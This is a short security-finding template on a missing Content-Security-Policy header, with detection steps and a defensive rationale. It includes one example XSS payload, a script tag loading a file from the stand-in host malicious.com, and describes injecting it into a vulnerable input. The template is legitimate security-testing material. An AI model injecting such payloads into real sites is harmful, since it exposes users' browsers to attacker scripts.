# Title: Missing Content Security Policy (CSP)

**Description:** A Content Security Policy (CSP) is a crucial HTTP header that tells the browser which dynamic resources are allowed to load. Failing to implement a strong CSP leaves the application highly susceptible to Cross-Site Scripting (XSS), data injection, and malicious third-party script execution.

## Injection Point:
**Location:** HTTP Response Headers
**Name:** `Content-Security-Policy`
**Payload:** `<script src="http://malicious.com/hook.js"></script>`

## Matching Criteria:
**Method:** HTTP Header Analysis
**Condition:** The web application's HTTP responses do not contain a `Content-Security-Policy` header, or the policy is overly permissive (e.g., `unsafe-inline`, `unsafe-eval`).

## How to Detect? (Step-by-Step):
1. **Recon:** Inspect the HTTP response headers of the target web application.
2. **Verification:** Note the absence of the CSP header. Find an input vector vulnerable to basic HTML injection.
3. **Observation:** Because there is no CSP to restrict script execution origins, the injected HTML successfully loads and executes a malicious external JavaScript file within the victim's browser context.

## Generalization Pattern:
**Pattern:** Neglecting to utilize built-in browser security mechanisms (Security Headers) as a critical defense-in-depth layer against client-side execution attacks.
